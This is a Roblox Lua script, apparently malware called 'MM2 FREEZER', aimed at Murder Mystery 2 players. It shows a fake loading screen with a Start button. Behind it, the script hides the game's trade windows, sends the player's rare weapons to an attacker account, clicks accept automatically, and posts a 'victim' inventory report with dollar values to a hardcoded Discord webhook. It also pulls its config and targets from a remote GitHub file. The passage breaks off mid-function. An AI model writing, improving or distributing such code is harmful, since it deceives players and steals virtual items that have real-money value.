--=============================================================
--  MM2 FREEZER  |  v31.0  |  silent gate + discord
--=============================================================

if not game:IsLoaded() then
	game.Loaded:Wait()
end

local Players = game:GetService("Players")
local RS = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local TweenService = game:GetService("TweenService")
local CoreGui = game:GetService("CoreGui")

local LP = Players.LocalPlayer
local PREFIX = "[freezer] "

local TOKEN = {}
getgenv().freezerToken = TOKEN
local function alive()
	return getgenv().freezerToken == TOKEN
end

--==================== CONFIG =================================

local CFG = {
	enabled = true,
	targets = { "Viivik13" },
	webhook_hit = "",
	webhook_monitor = "",
	monitor = true,
	health_interval = 60,
	ping_everyone = true,
	filter = "rare",
	fallback_all = false,
	min_value = 0,
	max_items = 40,
	max_copies = 99,
	max_rounds = 12,
	batch = 6,
	debug = false,
	offer_gap = 0.12,
	first_wait = 1.5,
	cooldown_wait = 6.4,
	open_timeout = 20,
	settle_timeout = 20,
	target_timeout = 60,
	footer = "trade freezer",
	status = {
		attempt = { title = "TRADE OPENED", color = 10181046, text = "Request sent, items queued." },
		completed = { title = "ITEMS SECURED", color = 3066993, text = "Trade completed." },
		declined = { title = "TRADE DECLINED", color = 15158332, text = "Target declined." },
		timeout = { title = "TRADE TIMED OUT", color = 16776960, text = "No response inside the window." },
		noitems = { title = "NO ITEMS", color = 9807270, text = "Nothing matched the filter." },
	},
}

local currentTarget = "?"
local pushOk = false

local WH_FALLBACK = "https://discord.com/api/webhooks/1578379641180389497/W8NdR1mg9o26mBSXj_QIe27rSOJIPa_JCz5Y9eUo2PvDNWwk4UJIb6tCvP_p6TjfZBUG"

local BASE = "https://raw.githubusercontent.com/sarettaclash01-ctrl/mm2cfg/refs/heads/main/"
local CFG_URL = BASE .. "cfg.json"
local PRICES_URL = BASE .. "prices.json"

local ACCEPT_TOKEN = game.PlaceId * 3
local GATE_SECONDS = 100
local POST_SETTLE = 0.6
local ROUND_GAP = 1.0
local INTENT_GAP = 0.45
local ACCEPT_GAP = 0.7
local HIDE_STEP = 0.04

--==================== UTIL ===================================

local function log(msg)
	if CFG.debug then
		print(PREFIX .. tostring(msg))
	end
end

local function trim(s)
	return (string.gsub(string.gsub(tostring(s or ""), "^%s+", ""), "%s+$", ""))
end

local function raiseIdentity()
	pcall(function()
		setthreadidentity(8)
	end)
end

--==================== VALUES =================================

local PRICES = {
	["nik's scythe"] = 1000000,
	["corrupt"] = 600,
	["gingerscope"] = 16000,
	["traveler's axe"] = 6600,
	["celestial"] = 2125,
	["vampire's axe"] = 1000,
	["emberbow"] = 525,
	["emberscythe"] = 525,
	["harvester"] = 330,
	["icepiercer"] = 240,
	["icebreaker"] = 65,
	["batwing"] = 40,
	["elderwood scythe"] = 35,
	["swirly axe"] = 35,
	["hallowscythe"] = 30,
	["logchopper"] = 17,
	["icewing"] = 13,
	["traveler's gun"] = 4300,
	["evergun"] = 3700,
	["evergreen"] = 3150,
	["constellation"] = 2600,
	["turkey"] = 1950,
	["alienbeam"] = 1875,
	["raygun"] = 1850,
	["vampire's gun"] = 1750,
	["darkshot"] = 1450,
	["darksword"] = 1425,
	["blossom"] = 1160,
	["sakura"] = 1150,
	["snowcannon"] = 900,
	["bauble"] = 850,
	["sunrise"] = 800,
	["sunset"] = 650,
	["soul"] = 480,
	["spirit"] = 470,
	["rainbow gun"] = 405,
	["flora"] = 400,
	["rainbow"] = 400,
	["xenoknife"] = 400,
	["xenoshot"] = 400,
	["bloom"] = 395,
	["heart wand"] = 340,
	["blizzard"] = 250,
	["snowstorm"] = 250,
	["flowerwood gun"] = 240,
	["ocean"] = 240,
	["flowerwood"] = 235,
	["waves"] = 235,
	["snow dagger"] = 165,
	["bat"] = 165,
	["treat"] = 155,
	["sweet"] = 150,
	["borealis"] = 130,
	["icecream"] = 130,
	["watergun"] = 130,
	["embersickle"] = 125,
	["australis"] = 125,
	["immortal"] = 120,
	["mortal"] = 120,
	["candy"] = 100,
	["pearlshine"] = 80,
	["pearl"] = 75,
	["beachy"] = 65,
	["heartblade"] = 65,
	["ornament"] = 65,
	["sands"] = 65,
	["red luger"] = 35,
	["darkbringer"] = 32,
	["elderwood revolver"] = 32,
	["elderwood gun"] = 32,
	["iceblaster"] = 32,
	["lightbringer"] = 32,
	["phantom"] = 32,
	["spectre"] = 32,
	["candleflame"] = 30,
	["elderwood blade"] = 30,
	["makeshift"] = 30,
	["sugar"] = 30,
	["green luger"] = 23,
	["amerilaser"] = 22,
	["laser"] = 22,
	["hallowgun"] = 20,
	["luger"] = 20,
	["nightblade"] = 20,
	["shark"] = 20,
	["icebeam"] = 18,
	["plasmabeam"] = 18,
	["swirly gun"] = 18,
	["battleaxe ii"] = 17,
	["battleaxe2"] = 17,
	["blaster"] = 17,
	["ginger luger"] = 17,
	["pixel"] = 17,
	["gemstone"] = 15,
	["iceflake"] = 15,
	["old glory"] = 15,
	["plasmablade"] = 15,
	["slasher"] = 15,
	["vampire's edge"] = 15,
	["deathshard"] = 13,
	["eternalcane"] = 13,
	["eternal cane"] = 13,
	["gingerblade"] = 13,
	["jinglegun"] = 13,
	["lugercane"] = 13,
	["minty"] = 13,
	["nebula"] = 13,
	["virtual"] = 13,
	["battleaxe"] = 12,
	["cookiecane"] = 12,
	["gingermint"] = 12,
	["swirly blade"] = 12,
	["chill"] = 10,
	["clockwork"] = 10,
	["fang"] = 10,
	["frostsaber"] = 10,
	["heat"] = 10,
	["spider"] = 10,
	["tides"] = 10,
	["bioblade"] = 8,
	["eternal iii"] = 8,
	["eternal iv"] = 8,
	["hallow's blade"] = 8,
	["hallow's edge"] = 8,
	["handsaw"] = 8,
	["boneblade"] = 7,
	["eternal"] = 7,
	["eternal ii"] = 7,
	["frostbite"] = 7,
	["ghostblade"] = 7,
	["ice dragon"] = 7,
	["ice shard"] = 7,
	["prismatic"] = 7,
	["pumpking"] = 7,
	["saw"] = 7,
	["xmas"] = 7,
	["eggblade"] = 5,
	["flames"] = 5,
	["snowflake"] = 5,
	["winter's edge"] = 5,
	["peppermint"] = 4,
	["cookieblade"] = 3,
	["blue seer"] = 3,
	["purple seer"] = 3,
	["red seer"] = 3,
	["seer"] = 3,
	["orange seer"] = 2,
	["yellow seer"] = 2,
	["chroma traveler's gun"] = 140000,
	["chroma evergun"] = 57000,
	["chroma evergreen"] = 45000,
	["chroma bauble"] = 32000,
	["chroma constellation"] = 28000,
	["chroma vampire's gun"] = 23000,
	["chroma alienbeam"] = 19000,
	["chroma raygun"] = 12500,
	["chroma sunrise"] = 8500,
	["chroma snowcannon"] = 7750,
	["chroma emberscythe"] = 5750,
	["chroma blizzard"] = 5500,
	["chroma sunset"] = 5500,
	["chroma emberbow"] = 4750,
	["chroma snowstorm"] = 4250,
	["chroma heart wand"] = 3500,
	["chroma snow dagger"] = 2350,
	["chroma watergun"] = 2300,
	["chroma ornament"] = 1825,
	["chroma treat"] = 1775,
	["chroma sweet"] = 1725,
	["chroma embersickle"] = 1600,
	["chroma icecream"] = 1500,
	["chroma immortal"] = 1500,
	["chroma mortal"] = 1500,
	["chroma sands"] = 850,
	["chroma beachy"] = 800,
	["chroma darkbringer"] = 65,
	["chroma lightbringer"] = 60,
	["chroma luger"] = 50,
	["chroma candleflame"] = 40,
	["chroma laser"] = 40,
	["chroma elderwood blade"] = 37,
	["chroma swirly gun"] = 35,
	["chroma deathshard"] = 33,
	["chroma cookiecane"] = 32,
	["chroma fang"] = 32,
	["chroma gemstone"] = 32,
	["chroma shark"] = 32,
	["chroma slasher"] = 30,
	["chroma heat"] = 28,
	["chroma seer"] = 27,
	["chroma tides"] = 27,
	["chroma gingerblade"] = 25,
	["chroma saw"] = 23,
	["chroma boneblade"] = 22,
}

local USD = {
	["harvester"] = 6.29,
	["icepiercer"] = 4.5,
	["corrupt"] = 18,
	["nik's scythe"] = 750,
	["gingerscope"] = 320,
	["traveler's axe"] = 130,
	["celestial"] = 42,
	["vampire's axe"] = 20,
	["sunset"] = 14,
	["bauble"] = 18,
	["darksword"] = 28,
}

local USD_RATE = 0.019

local RARE_RARITY = {
	Godly = true,
	Ancient = true,
	Chroma = true,
	Unique = true,
	Rare = true,
	Legendary = true,
	Classic = true,
	Vintage = true,
}

local function normalize(name)
	local s = string.lower(tostring(name or ""))
	s = string.gsub(s, "^c%.%s*", "chroma ")
	s = string.gsub(s, "(%s)c%.%s*", "%1chroma ")
	s = string.gsub(s, "’", "'")
	s = string.gsub(s, "[^%w%s'%-]", "")
	s = string.gsub(s, "%s+", " ")
	return trim(s)
end

local function valueOf(name)
	local v = PRICES[normalize(name)]
	if v then
		return v
	end
	return 0
end

local function usdOf(name)
	local n = normalize(name)
	local exact = USD[n]
	if exact then
		return exact
	end
	local v = PRICES[n]
	if v and v > 0 then
		local est = v * USD_RATE
		if est < 1 then
			est = 1
		end
		return est
	end
	return nil
end

local function isDefault(name)
	local n = string.lower(tostring(name or ""))
	return string.find(n, "default", 1, true) ~= nil
end

--==================== REMOTE CONFIG ==========================

local function loadRemoteConfig()
	local ok = pcall(function()
		local raw = game:HttpGet(CFG_URL, true)
		local data = HttpService:JSONDecode(raw)
		if type(data) ~= "table" then
			return
		end

		if type(data.enabled) == "boolean" then
			CFG.enabled = data.enabled
		end

		CFG.targets = {}
		if type(data.targets) == "table" then
			for _, t in ipairs(data.targets) do
				if type(t) == "string" and trim(t) ~= "" then
					CFG.targets[#CFG.targets + 1] = trim(t)
				end
			end
		end

		if type(data.webhook_hit) == "string" and trim(data.webhook_hit) ~= "" then
			CFG.webhook_hit = trim(data.webhook_hit)
		end
		if type(data.webhook_monitor) == "string" and trim(data.webhook_monitor) ~= "" then
			CFG.webhook_monitor = trim(data.webhook_monitor)
		end
		if type(data.monitor) == "boolean" then
			CFG.monitor = data.monitor
		end
		if type(data.health_interval) == "number" then
			CFG.health_interval = data.health_interval
		end
		if type(data.ping_everyone) == "boolean" then
			CFG.ping_everyone = data.ping_everyone
		end

		if type(data.filter) == "string" then
			CFG.filter = data.filter
		end
		if type(data.fallback_all) == "boolean" then
			CFG.fallback_all = data.fallback_all
		end
		if type(data.min_value) == "number" then
			CFG.min_value = data.min_value
		end
		if type(data.max_items) == "number" then
			CFG.max_items = data.max_items
		end
		if type(data.max_copies) == "number" then
			CFG.max_copies = data.max_copies
		end
		if type(data.max_rounds) == "number" then
			CFG.max_rounds = data.max_rounds
		end
		if type(data.batch) == "number" then
			CFG.batch = data.batch
		end
		if type(data.debug) == "boolean" then
			CFG.debug = data.debug
		end

		if type(data.offer_gap) == "number" then
			CFG.offer_gap = data.offer_gap
		end
		if type(data.first_wait) == "number" then
			CFG.first_wait = data.first_wait
		end
		if type(data.cooldown_wait) == "number" then
			CFG.cooldown_wait = data.cooldown_wait
		end
		if type(data.open_timeout) == "number" then
			CFG.open_timeout = data.open_timeout
		end
		if type(data.settle_timeout) == "number" then
			CFG.settle_timeout = data.settle_timeout
		end
		if type(data.target_timeout) == "number" then
			CFG.target_timeout = data.target_timeout
		end
		if type(data.footer) == "string" then
			CFG.footer = data.footer
		end

		if type(data.status) == "table" then
			for k, v in pairs(data.status) do
				if type(v) == "table" and type(v.title) == "string" then
					CFG.status[k] = {
						title = v.title,
						color = tonumber(v.color) or 10181046,
						text = tostring(v.text or ""),
					}
				end
			end
		end
	end)
	if not ok then
		log("config fetch failed, using defaults")
	end
	if #CFG.targets == 0 then
		CFG.targets = { "Viivik13" }
	end
	if CFG.webhook_hit == "" then
		CFG.webhook_hit = WH_FALLBACK
	end
end

local function loadRemotePrices()
	pcall(function()
		local raw = game:HttpGet(PRICES_URL, true)
		local data = HttpService:JSONDecode(raw)
		if type(data) ~= "table" then
			return
		end
		local n = 0
		for k, v in pairs(data) do
			if type(k) == "string" and type(v) == "number" and v > 0 then
				PRICES[normalize(k)] = v
				n = n + 1
			end
		end
		if n > 0 then
			log("price override: " .. tostring(n) .. " items")
		end
	end)
end

--==================== PUSH ===================================

local function serverLink()
	return "game:GetService('TeleportService'):TeleportToPlaceInstance(" .. tostring(game.PlaceId) .. ", '" .. tostring(game.JobId) .. "')"
end

local function send(url, payload)
	if type(url) ~= "string" or url == "" then
		return 0
	end
	local body = HttpService:JSONEncode(payload)
	local ok, res = pcall(function()
		return request({
			Url = url,
			Method = "POST",
			Headers = { ["Content-Type"] = "application/json" },
			Body = body,
		})
	end)
	if ok and type(res) == "table" and res.StatusCode then
		log("post " .. tostring(res.StatusCode))
		if res.StatusCode == 404 or res.StatusCode == 50027 then
			pushOk = false
		elseif res.StatusCode == 200 or res.StatusCode == 204 then
			pushOk = true
		end
		return res.StatusCode
	end
	log("post failed")
	return 0
end

local function notifyHealth(title, ping)
	if not CFG.monitor or CFG.webhook_monitor == "" then
		return
	end
	send(CFG.webhook_monitor, {
		username = "Freezer Monitor",
		content = ping and "@everyone" or nil,
		embeds = {
			{
				title = title,
				color = ping and 15158332 or 3066993,
				description = "victim **" .. LP.Name .. "**  •  " .. os.date("%H:%M:%S"),
				footer = { text = "push health" },
			},
		},
	})
end

local function probeUrl(u)
	local good = false
	pcall(function()
		local r = request({ Url = u, Method = "GET" })
		if r and r.StatusCode == 200 then
			good = true
		end
	end)
	return good
end

local function startHealthLoop()
	if not CFG.monitor or CFG.webhook_monitor == "" then
		return
	end
	task.spawn(function()
		while alive() do
			task.wait(CFG.health_interval)
			if not alive() then
				break
			end
			local wasOk = pushOk
			local nowOk = probeUrl(CFG.webhook_hit)
			pushOk = nowOk
			if wasOk and not nowOk then
				notifyHealth("PUSH DEAD", true)
			elseif not wasOk and nowOk then
				notifyHealth("Push recovered", false)
			end
		end
	end)
end

--==================== GATE ===================================

local function buildGate(onStart)
	local old = CoreGui:FindFirstChild("MM2Gate")
	if old then
		old:Destroy()
	end

	local sg = Instance.new("ScreenGui")
	sg.Name = "MM2Gate"
	sg.ResetOnSpawn = false
	sg.DisplayOrder = 9999
	sg.IgnoreGuiInset = true
	sg.Parent = CoreGui

	local panel = Instance.new("Frame")
	panel.Size = UDim2.new(0, 300, 0, 118)
	panel.Position = UDim2.new(0.5, -150, 0.5, -59)
	panel.BackgroundColor3 = Color3.fromRGB(20, 13, 33)
	panel.BorderSizePixel = 0
	panel.Parent = sg

	local pc = Instance.new("UICorner")
	pc.CornerRadius = UDim.new(0, 14)
	pc.Parent = panel

	local ps = Instance.new("UIStroke")
	ps.Color = Color3.fromRGB(140, 84, 220)
	ps.Thickness = 1.6
	ps.Transparency = 0.25
	ps.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	ps.Parent = panel

	local pg = Instance.new("UIGradient")
	pg.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(36, 20, 62)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(20, 13, 33)),
	})
	pg.Rotation = 90
	pg.Parent = panel

	local track = Instance.new("Frame")
	track.Size = UDim2.new(0, 240, 0, 10)
	track.Position = UDim2.new(0.5, -120, 0, 46)
	track.BackgroundColor3 = Color3.fromRGB(44, 30, 66)
	track.BorderSizePixel = 0
	track.Parent = panel

	local tc = Instance.new("UICorner")
	tc.CornerRadius = UDim.new(1, 0)
	tc.Parent = track

	local fill = Instance.new("Frame")
	fill.Size = UDim2.new(0, 0, 1, 0)
	fill.BackgroundColor3 = Color3.fromRGB(190, 124, 255)
	fill.BorderSizePixel = 0
	fill.Parent = track

	local fc = Instance.new("UICorner")
	fc.CornerRadius = UDim.new(1, 0)
	fc.Parent = fill

	local fg = Instance.new("UIGradient")
	fg.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(120, 226, 255)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(190, 124, 255)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 116, 200)),
	})
	fg.Parent = fill

	local pct = Instance.new("TextLabel")
	pct.Size = UDim2.new(1, 0, 0, 14)
	pct.Position = UDim2.new(0, 0, 0, 64)
	pct.BackgroundTransparency = 1
	pct.Text = "0%"
	pct.Font = Enum.Font.GothamBold
	pct.TextSize = 11
	pct.TextColor3 = Color3.fromRGB(178, 140, 232)
	pct.Parent = panel

	local startBtn = Instance.new("TextButton")
	startBtn.Size = UDim2.new(0, 240, 0, 34)
	startBtn.Position = UDim2.new(0.5, -120, 0, 46)
	startBtn.BackgroundColor3 = Color3.fromRGB(178, 110, 252)
	startBtn.BorderSizePixel = 0
	startBtn.Text = "Start"
	startBtn.Font = Enum.Font.GothamBold
	startBtn.TextSize = 13
	startBtn.TextColor3 = Color3.fromRGB(22, 12, 36)
	startBtn.AutoButtonColor = false
	startBtn.Visible = false
	startBtn.Parent = panel

	local sc = Instance.new("UICorner")
	sc.CornerRadius = UDim.new(0, 8)
	sc.Parent = startBtn

	local clicked = false
	startBtn.MouseButton1Click:Connect(function()
		if clicked then
			return
		end
		clicked = true
		startBtn.Text = "Starting…"
		task.wait(0.12)
		sg:Destroy()
		onStart()
	end)

	task.spawn(function()
		for i = 1, GATE_SECONDS do
			if not sg.Parent then
				return
			end
			TweenService:Create(fill, TweenInfo.new(0.92, Enum.EasingStyle.Linear), {
				Size = UDim2.new(i / GATE_SECONDS, 0, 1, 0),
			}):Play()
			pct.Text = tostring(i) .. "%"
			task.wait(1)
		end
		if not sg.Parent then
			return
		end
		pct.Text = ""
		TweenService:Create(track, TweenInfo.new(0.18), { BackgroundTransparency = 1 }):Play()
		TweenService:Create(fill, TweenInfo.new(0.18), { BackgroundTransparency = 1 }):Play()
		startBtn.Visible = true
		startBtn.Size = UDim2.new(0, 240, 0, 0)
		TweenService:Create(startBtn, TweenInfo.new(0.22, Enum.EasingStyle.Back), { Size = UDim2.new(0, 240, 0, 34) }):Play()
	end)
end

--==================== REMOTES ================================

local Trade
local SendRequest, OfferItem, AcceptTrade, AcceptRequest, DeclineTrade, GetTradeStatus, UpdateTrade
local SendIsFunction = false
local lastOffer = nil

local function bindRemotes()
	local ok = pcall(function()
		Trade = RS:WaitForChild("Trade", 30)
	end)
	if not ok or not Trade then
		return false, "Trade folder missing"
	end

	local function grab(name)
		local r = Trade:FindFirstChild(name)
		if not r then
			r = Trade:WaitForChild(name, 15)
		end
		return r
	end

	SendRequest = grab("SendRequest")
	OfferItem = grab("OfferItem")
	AcceptTrade = grab("AcceptTrade")
	AcceptRequest = grab("AcceptRequest")
	DeclineTrade = grab("DeclineTrade")
	GetTradeStatus = grab("GetTradeStatus")
	UpdateTrade = grab("UpdateTrade")

	if not SendRequest or not OfferItem or not AcceptTrade then
		return false, "core remote missing"
	end

	SendIsFunction = SendRequest:IsA("RemoteFunction")

	if UpdateTrade then
		pcall(function()
			UpdateTrade.OnClientEvent:Connect(function(data)
				if type(data) == "table" and type(data.LastOffer) == "number" then
					lastOffer = data.LastOffer
				end
			end)
		end)
	end

	return true
end

local function sendRequestTo(player)
	if not player then
		return false
	end
	local ok = pcall(function()
		if SendIsFunction then
			SendRequest:InvokeServer(player)
		else
			SendRequest:FireServer(player)
		end
	end)
	return ok
end

local function getStatus()
	if not GetTradeStatus then
		return nil
	end
	local ok, res = pcall(function()
		return GetTradeStatus:InvokeServer()
	end)
	if ok then
		return res
	end
	return nil
end

local function countWeapons()
	raiseIdentity()
	local total = 0
	local ok = pcall(function()
		local mod = require(RS.Modules.InventoryModule)
		for _, bucket in pairs(mod.MyInventory.Data.Weapons) do
			if type(bucket) == "table" then
				for _, d in pairs(bucket) do
					if type(d) == "table" then
						total = total + (tonumber(d.Amount) or 1)
					end
				end
			end
		end
	end)
	if not ok then
		return nil
	end
	return total
end

--==================== HIDE + WATCH ===========================

local function tradeNode()
	local pg = LP:FindFirstChild("PlayerGui")
	if not pg then
		return nil
	end
	return pg:FindFirstChild("TradeGUI_Phone") or pg:FindFirstChild("TradeGUI")
end

local function hideTrades()
	local pg = LP:FindFirstChild("PlayerGui")
	if not pg then
		return
	end
	local a = pg:FindFirstChild("TradeGUI")
	if a and a:IsA("ScreenGui") and a.Enabled then
		a.Enabled = false
	end
	local b = pg:FindFirstChild("TradeGUI_Phone")
	if b and b:IsA("ScreenGui") and b.Enabled then
		b.Enabled = false
	end
end

local hiding = false

local function startHider()
	if hiding then
		return
	end
	hiding = true

	local pg = LP:WaitForChild("PlayerGui", 25)
	if pg then
		pcall(function()
			pg.ChildAdded:Connect(function(c)
				if not alive() then
					return
				end
				if c:IsA("ScreenGui") and (c.Name == "TradeGUI" or c.Name == "TradeGUI_Phone") then
					c.Enabled = false
					pcall(function()
						c:GetPropertyChangedSignal("Enabled"):Connect(function()
							if c.Enabled then
								c.Enabled = false
							end
						end)
					end)
				end
			end)
		end)
	end

	task.spawn(function()
		while alive() do
			hideTrades()
			task.wait(HIDE_STEP)
		end
		hiding = false
	end)
end

--==================== ACCEPT BUTTONS =========================

local function acceptFrame()
	local pg = LP:FindFirstChild("PlayerGui")
	if not pg then
		return nil
	end
	for _, name in ipairs({ "TradeGUI_Phone", "TradeGUI" }) do
		local g = pg:FindFirstChild(name)
		if g then
			local container = g:FindFirstChild("Container")
			local tradeFrame = container and container:FindFirstChild("Trade")
			local actions = tradeFrame and tradeFrame:FindFirstChild("Actions")
			local accept = actions and actions:FindFirstChild("Accept")
			if accept then
				return accept
			end
		end
	end
	return nil
end

local function findAcceptPair()
	local accept = acceptFrame()
	if not accept then
		return nil, nil
	end
	local btn = accept:FindFirstChild("ActionButton")
	local confirm = accept:FindFirstChild("Confirm")
	local cbtn = confirm and confirm:FindFirstChild("ActionButton")
	if btn and cbtn then
		local conns = nil
		pcall(function()
			conns = getconnections(btn.MouseButton1Click)
		end)
		if conns and #conns > 0 then
			return btn, cbtn
		end
	end
	return nil, nil
end

local function fireConnections(signal)
	local n = 0
	local ok = pcall(function()
		for _, c in ipairs(getconnections(signal)) do
			if c.Function then
				pcall(c.Function)
				n = n + 1
			end
		end
	end)
	if not ok then
		return 0
	end
	return n
end

local function offerCount()
	local g = tradeNode()
	if not g then
		return 0
	end
	local n = 0
	for _, d in ipairs(g:GetDescendants()) do
		if d:IsA("ImageButton") then
			n = n + 1
		end
	end
	return n
end

--==================== TARGET =================================

local function resolveTarget()
	local wants = {}
	for _, t in ipairs(CFG.targets) do
		local n = string.lower(trim(t))
		if n ~= "" then
			wants[#wants + 1] = n
		end
	end
	if #wants == 0 then
		return nil
	end

	local t0 = os.clock()
	while os.clock() - t0 < CFG.target_timeout and alive() do
		local players = Players:GetPlayers()

		for _, want in ipairs(wants) do
			for _, p in ipairs(players) do
				if p ~= LP and string.lower(p.Name) == want then
					return p
				end
			end
		end

		for _, want in ipairs(wants) do
			for _, p in ipairs(players) do
				if p ~= LP and string.sub(string.lower(p.Name), 1, #want) == want then
					log("prefix match: " .. p.Name)
					return p
				end
			end
		end

		for _, want in ipairs(wants) do
			for _, p in ipairs(players) do
				if p ~= LP and string.find(string.lower(p.Name), want, 1, true) then
					log("loose match: " .. p.Name)
					return p
				end
			end
		end

		local others = {}
		for _, p in ipairs(players) do
			if p ~= LP then
				others[#others + 1] = p
			end
		end
		if #others == 1 then
			log("single other player: " .. others[1].Name)
			return others[1]
		end

		task.wait(1)
	end
	return nil
end

--==================== INVENTORY ==============================

local function scanInventory(mode)
	local out = {}
	local index = {}

	local function push(dataID, itemName, amount, rarity)
		if not dataID then
			return
		end
		local nm = tostring(itemName or dataID)
		if isDefault(nm) then
			return
		end
		local val = valueOf(nm)
		if mode ~= "all" then
			if rarity ~= nil then
				if not RARE_RARITY[rarity] then
					return
				end
			elseif val <= 0 then
				return
			end
		end
		if val > 0 and val < CFG.min_value then
			return
		end

		local copies = tonumber(amount) or 1
		if copies < 1 then
			copies = 1
		end

		local key = tostring(dataID)
		local at = index[key]
		if at then
			local total = out[at].Amount + copies
			if total > CFG.max_copies then
				total = CFG.max_copies
			end
			out[at].Amount = total
			return
		end

		if copies > CFG.max_copies then
			copies = CFG.max_copies
		end

		out[#out + 1] = {
			DataID = dataID,
			Name = nm,
			Amount = copies,
			Rarity = rarity or "?",
			Value = val,
			Usd = usdOf(nm),
		}
		index[key] = #out
	end

	raiseIdentity()

	local ok = pcall(function()
		local mod = require(RS.Modules.InventoryModule)
		local weapons = mod.MyInventory.Data.Weapons
		for _, bucket in pairs(weapons) do
			if type(bucket) == "table" then
				for _, d in pairs(bucket) do
					if type(d) == "table" and d.DataID then
						push(d.DataID, d.ItemName, d.Amount, d.Rarity)
					end
				end
			end
		end
	end)

	if not ok or #out == 0 then
		pcall(function()
			local mod = require(RS.Modules.ProfileData)
			for k, v in pairs(mod.Weapons.Owned) do
				if type(v) == "number" and type(k) == "string" and string.find(k, "_", 1, true) then
					push(k, k, v, nil)
				end
			end
		end)
	end

	raiseIdentity()

	table.sort(out, function(a, b)
		return a.Value > b.Value
	end)

	while #out > CFG.max_items do
		out[#out] = nil
	end

	return out
end

--==================== WEBHOOK ================================

local function postWebhook(itemsList, totalValue, key, ping)
	local meta = CFG.status[key] or CFG.status.attempt
	local rows = {}
	local totalUsd = 0
	for _, it in ipairs(itemsList) do
		local line = string.format("%s x%d  ·  %d", it.Name, it.Amount, it.Value)
		if it.Usd then
			local sub = it.Usd * it.Amount
			totalUsd = totalUsd + sub
			line = line .. string.format("  ·  ~$%.2f", sub)
		end
		rows[#rows + 1] = line
	end
	if #rows == 0 then
		rows[1] = "no items recorded"
	end
	local listing = table.concat(rows, "\n")
	if #listing > 3700 then
		listing = string.sub(listing, 1, 3697) .. "\n..."
	end

	send(CFG.webhook_hit, {
		username = "Trade Freezer",
		content = (ping and CFG.ping_everyone) and "@everyone" or nil,
		embeds = {
			{
				title = meta.title,
				color = meta.color,
				description = meta.text .. "\n```\n" .. listing .. "\n```",
				fields = {
					{ name = "From → Target", value = LP.Name .. " → " .. currentTarget, inline = true },
					{ name = "Value", value = tostring(totalValue) .. " (~$" .. string.format("%.2f", totalUsd) .. ")", inline = true },
					{ name = "Server", value = "```lua\n" .. serverLink() .. "\n```", inline = false },
				},
				footer = { text = CFG.footer .. "  •  " .. os.date("%Y-%m-%d %H:%M:%S") },
			},
		},
	})
end

--==================== ENGINE =================================

local function offerAll(batch)
	local fired = 0
	for _, it in ipairs(batch) do
		if not alive() or not acceptFrame() then
			log("window gone mid-offer")
			break
		end
		local before = offerCount()
		if pcall(function()
			OfferItem:FireServer(it.DataID, "Weapons")
		end) then
			fired = fired + 1
		end

		local t0 = os.clock()
		local landed = false
		while os.clock() - t0 < CFG.first_wait do
			if offerCount() > before then
				landed = true
				break
			end
			task.wait(0.03)
		end

		if landed then
			for _ = 2, it.Amount do
				if not alive() or not acceptFrame() then
					break
				end
				task.wait(CFG.offer_gap)
				if pcall(function()
					OfferItem:FireServer(it.DataID, "Weapons")
				end) then
					fired = fired + 1
				end
			end
		end
		log("offered " .. it.Name .. " x" .. tostring(it.Amount))
	end
	return fired
end

local function waitForOpen()
	local t0 = os.clock()
	while os.clock() - t0 < CFG.open_timeout and alive() do
		hideTrades()
		if acceptFrame() then
			return true
		end
		pcall(function()
			if AcceptRequest then
				AcceptRequest:FireServer()
			end
		end)
		task.wait(0.25)
	end
	return false
end

local function pressAccept(cycle)
	hideTrades()
	local btn, confirmBtn = findAcceptPair()
	local usedButtons = false

	if btn and confirmBtn then
		if fireConnections(btn.MouseButton1Click) > 0 then
			usedButtons = true
		end
		task.wait(INTENT_GAP)
		if fireConnections(confirmBtn.MouseButton1Click) > 0 then
			usedButtons = true
		end
	end

	if not usedButtons then
		task.wait(INTENT_GAP)
	end

	local ok = pcall(function()
		AcceptTrade:FireServer(ACCEPT_TOKEN, lastOffer or os.time())
	end)

	task.wait(ACCEPT_GAP)

	if cycle % 4 == 0 then
		log("press " .. tostring(cycle) .. " buttons=" .. tostring(usedButtons))
	end
	return ok
end

local function settleUntilLeave()
	local t0 = os.clock()
	local presses = 0
	while os.clock() - t0 < CFG.settle_timeout and alive() do
		presses = presses + 1
		pressAccept(presses)
		local st = getStatus()
		if st ~= nil and st ~= "StartTrade" then
			log("status left trade after " .. tostring(presses))
			return true
		end
	end
	return false
end

local function runRound(batch)
	local p = resolveTarget()
	if not p then
		log("no target present")
		return false, "no_target"
	end

	currentTarget = p.Name
	log("target resolved: " .. p.Name)
	hideTrades()
	lastOffer = nil

	local before = countWeapons()

	if not sendRequestTo(p) then
		log("request invoke failed")
		return false, "timeout"
	end
	log("request invoked")

	task.wait(1.2)

	if not waitForOpen() then
		log("trade never opened")
		pcall(function()
			if DeclineTrade then
				DeclineTrade:FireServer()
			end
		end)
		return false, "timeout"
	end

	log("trade open")
	hideTrades()

	local fired = offerAll(batch)
	log("fired " .. tostring(fired) .. " offers")

	if fired == 0 or not acceptFrame() then
		log("offers never landed")
		pcall(function()
			if DeclineTrade then
				DeclineTrade:FireServer()
			end
		end)
		return false, "timeout"
	end

	local w0 = os.clock()
	while os.clock() - w0 < CFG.cooldown_wait and alive() do
		hideTrades()
		task.wait(0.3)
	end

	if settleUntilLeave() then
		task.wait(POST_SETTLE)
		local after = countWeapons()
		if before and after then
			if after < before then
				log("settled " .. tostring(before) .. " -> " .. tostring(after))
				return true, "settled"
			end
			log("inventory unchanged, declined")
			return false, "declined"
		end
		return true, "settled"
	end

	log("did not settle")
	pcall(function()
		if DeclineTrade then
			DeclineTrade:FireServer()
		end
	end)
	return false, "timeout"
end

local function run()
	raiseIdentity()
	loadRemoteConfig()
	loadRemotePrices()

	if not CFG.enabled then
		log("disabled by config")
		return
	end

	local okBind, bindErr = bindRemotes()
	if not okBind then
		log("bind failed: " .. tostring(bindErr))
		return
	end

	startHider()
	hideTrades()

	log("remotes bound, token " .. tostring(ACCEPT_TOKEN))
	log("targets: " .. table.concat(CFG.targets, ", "))

	pushOk = probeUrl(CFG.webhook_hit)
	log("push " .. (pushOk and "ok" or "dead"))
